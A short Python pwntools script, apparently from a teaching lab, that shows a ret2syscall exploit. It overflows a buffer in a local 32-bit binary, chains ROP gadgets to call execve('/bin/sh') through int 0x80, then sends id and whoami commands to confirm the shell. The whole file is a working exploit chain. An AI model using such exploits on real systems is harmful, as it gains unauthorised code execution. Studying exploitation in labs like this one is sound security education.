#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2syscall 演示脚本：摆寄存器 + int 0x80 执行 execve，输出干净。"""
from pwn import *
import os
import time

context(arch='i386', os='linux', log_level='error')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2syscall')
POP_EAX = 0x080bb196
POP_ECX_EBX = 0x0806eb91
POP_EDX = 0x0806eb6a
INT_80 = 0x08049421
BINSH = 0x080be408
OFFSET = 0x6c + 4


def main():
    payload = b'A' * OFFSET
    payload += p32(POP_EAX) + p32(11)
    payload += p32(POP_ECX_EBX) + p32(0) + p32(BINSH)
    payload += p32(POP_EDX) + p32(0)
    payload += p32(INT_80)

    sh = process(BIN)
    sh.sendline(payload)
    time.sleep(0.5)          # 等 gets 读完、int 0x80 进入 /bin/sh
    sh.sendline(b'echo; echo "uid=$(id -u)($(id -un))"; whoami; uname -m; echo __PWNED__')
    out = sh.recvrepeat(2)
    print(out.decode(errors='replace'))
    sh.close()


if __name__ == '__main__':
    main()
